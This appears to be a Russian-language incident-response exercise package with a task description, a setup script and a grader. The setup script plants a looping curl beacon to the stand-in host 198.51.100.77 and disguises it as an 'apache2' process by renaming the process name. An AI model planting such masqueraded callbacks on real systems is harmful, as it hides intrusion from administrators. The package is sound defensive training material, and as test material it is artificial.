# Инцидент
Обнаружена подозрительная сетевая активность: процесс с именем `apache2` инициирует исходящие соединения на IP `198.51.100.77` порт 8888. На самом деле это обратный шелл, запущенный злоумышленником.

Ваши действия (от sandbox с sudo):
1. Найдите процесс, связанный с этой активностью (ориентируйтесь на имя `apache2` и аргументы).
2. Остановите процесс.
3. Удалите вредоносный скрипт `/tmp/.reverse.sh`.
4. Заблокируйте IP `198.51.100.77` в iptables (исходящий трафик).
5. Создайте файл `/home/sandbox/shell_blocked.txt` со словом `BLOCKED`.
break.sh
#!/bin/bash
# Создаём скрипт обратного шелла
cat > /tmp/.reverse.sh << 'EOF'
#!/bin/bash
while true; do
    curl -s http://198.51.100.77:8888/ &>/dev/null
    sleep 30
done
EOF
chmod +x /tmp/.reverse.sh

# Запускаем его под фальшивым именем apache2
cp /bin/bash /tmp/.apache2_fake
/tmp/.apache2_fake /tmp/.reverse.sh &
PID=$!
echo -n "apache2" > /proc/$PID/comm
disown
check.sh
#!/bin/bash
FLAG_FILE="/home/sandbox/shell_blocked.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "BLOCKED" ]; then
    echo "Флаг не установлен."; exit 1
fi

if pgrep -f '/tmp/.reverse.sh' >/dev/null; then
    echo "Процесс обратного шелла всё ещё активен."; exit 1
fi

if [ -f /tmp/.reverse.sh ]; then
    echo "Скрипт не удалён."; exit 1
fi

if ! sudo iptables -L OUTPUT -n | grep -q '198.51.100.77'; then
    echo "IP не заблокирован."; exit 1
fi

exit 0